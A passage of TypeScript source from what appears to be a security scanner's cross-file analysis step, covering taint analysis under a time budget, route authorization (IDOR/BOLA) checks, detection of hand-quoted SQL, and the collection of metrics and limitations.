        analyzeBody(mod, body, scopeEnv, 0, new Set([fnId]), allowFrontend, allowBackend || Boolean(entry), enclosingOwner);
      }
    });

    // Also analyze top-level module statements (e.g., standalone frontend scripts outside functions)
    if (!isBudgetExhausted(budget)) {
      const program = mod.ast.program as AstNode | undefined;
      const topStmts = ((program?.body as AstNode[] | undefined) || []).filter(
        (s) =>
          s.type !== 'FunctionDeclaration' &&
          s.type !== 'ClassDeclaration' &&
          s.type !== 'ImportDeclaration',
      );
      if (topStmts.length > 0) {
        const topBlock: AstNode = { type: 'BlockStatement', body: topStmts };
        analyzeBody(mod, topBlock, createEmptyEnv(), 0, new Set([`${file.path}::<module>`]), allowFrontend, allowBackend);
      }
    }
  };

  // One enormous file must not use up the time of all the others, so those go last.
  const enormous = (mod: ParsedModule) => mod.file.content.length > 250_000;
  for (const mod of [...graph.allModules.filter((m) => !enormous(m)), ...graph.allModules.filter(enormous)]) {
    if (isBudgetExhausted(budget)) break;
    analyzeModule(mod);
  }
  const taintDurationMs = Math.max(0, Date.now() - taintStartMs);

  // Cross-File Express Route & Object-Level Authorization (BOLA / IDOR) Analysis
  const authStartMs = Date.now();
  let authDetectionsProduced = 0;
  let routesAnalyzed = 0;
  let protectedResourceRelationships = 0;
  let unresolvedAuthHelpers = 0;
  let provenAuthorizedRoutes: string[] = [];
  let guardedRoutes: string[] = [];
  let privilegedHandlers: { file: string; from: number; to: number }[] = [];
  // Reads the routes, not the data flow, so it runs even when the flow analysis had to stop early.
  if (mode !== 'frontend' && !budget.cancelled && !budget.abortSignal?.aborted) {
    const access = analyzeRouteAccess(graph, recordOwners(files));
    const authRes = runCrossFileAuthorizationAnalysis(graph, access.settled);
    guardedRoutes = [...access.guarded];
    privilegedHandlers = access.privileged;
    routesAnalyzed = authRes.metrics.routesAnalyzed;
    protectedResourceRelationships = authRes.metrics.protectedResourceRelationships;
    unresolvedAuthHelpers = authRes.metrics.unresolvedAuthHelpers;
    budget.findingsSuppressedBySanitizer += authRes.metrics.routesProvenAuthorized;
    provenAuthorizedRoutes = [...authRes.provenAuthorizedRoutes, ...access.settled];
    // The object-level trace says more about a route than the comparison with its siblings.
    const fromModel = access.detections.filter(({ covers }) => ![...authRes.detections, ...detections].some((d) => /IDOR|AUTHZ/.test(d.ruleId) && covers(d.file, d.line)));
    authDetectionsProduced = authRes.detections.length + fromModel.length;
    for (const det of [...authRes.detections, ...fromModel.map((d) => d.finding)]) {
      emitOnce(det);
    }
  }
  if (mode !== 'frontend' && !budget.cancelled) {
    for (const mod of graph.modulesByPath.values()) {
      if (isNotShipped(mod.file.path) || !/\b(?:select|insert|update|delete)\b/i.test(mod.file.content)) continue;
      for (const { line, from, to, name, node } of handQuotedSql(mod.file.content, mod.ast)) {
        // A traced request says more than the shape of the statement.
        if (detections.some((d) => d.cweId === 'CWE-89' && d.file === mod.file.path && d.line >= from && d.line <= to)) continue;
        const snippet = nodeText(mod.file.content, node);
        emitFinding('TAINT-SQL-INJECTION', 'sql-injection', 'CWE-89', 'Medium', 'Function Pastes Its Parameter Between Quotes in SQL', 'Pass the value as a query parameter; a quote in it ends the string.',
          makeSourceTaint(`parameter ${name}`, mod.file, from, name), mod.file, line, 1, snippet);
      }
    }
  }
  const authAnalysisDurationMs = Math.max(0, Date.now() - authStartMs);

  // Merge any budget exhaustions recorded during graph lookups (e.g. re-export depth cap)
  for (const r of graph.metrics.budgetExhaustedReasons) {
    recordRuntimeBudget(budget, r);
  }

  const limitations: string[] = [];
  if (budget.budgetExhaustedReasons.length > 0) {
    limitations.push(
      `Cross-file analysis budget reached: ${budget.budgetExhaustedReasons.join('; ')}.`,
    );
  }
  if (graph.metrics.unresolvedLocalImports > 0) {
    const sampleNote =
      graph.metrics.unresolvedImportSamples.length > 0
        ? ` (e.g. ${graph.metrics.unresolvedImportSamples.slice(0, 3).join(', ')})`
        : '';
    limitations.push(
      `${graph.metrics.unresolvedLocalImports} local/aliased import(s) could not be resolved in the ingested file set${sampleNote}; data flows through unresolved modules were not traced.`,
    );
  }

  const metrics: Layer3CrossFileMetrics = {
    ...graph.metrics,
    budgetExhaustedReasons: [...budget.budgetExhaustedReasons],
    cancelled: budget.cancelled || graph.metrics.cancelled,
    taintDurationMs,
    cmdiAnalysisDurationMs: budget.cmdiAnalysisDurationMs,
    authAnalysisDurationMs,
    totalDurationMs: Math.max(0, Date.now() - totalStartMs),
    callEdgesTraversed: budget.callInvocations,
    crossFileCallEdgesTraversed: budget.crossFileCallInvocations,
    taintStepsEvaluated: budget.taintStepsEvaluated,
    functionsAnalyzed: budget.functionsAnalyzed,
    flowsSkippedDueToBudgets: budget.flowsSkippedDueToBudgets,
    authDetectionsProduced,
    routesAnalyzed,
    protectedResourceRelationships,
    unresolvedAuthHelpers,
    findingsSuppressedBySanitizer: budget.findingsSuppressedBySanitizer,
  };

  return {
    detections,
    filesAnalyzed,
    metrics,
    limitations,
    provenSanitizedDomSinks: Array.from(provenSanitizedDomSinks),
    provenSafeSinks: Array.from(provenSafeSinks),
    provenAuthorizedRoutes,
    guardedRoutes,
    privilegedHandlers,
  };
}
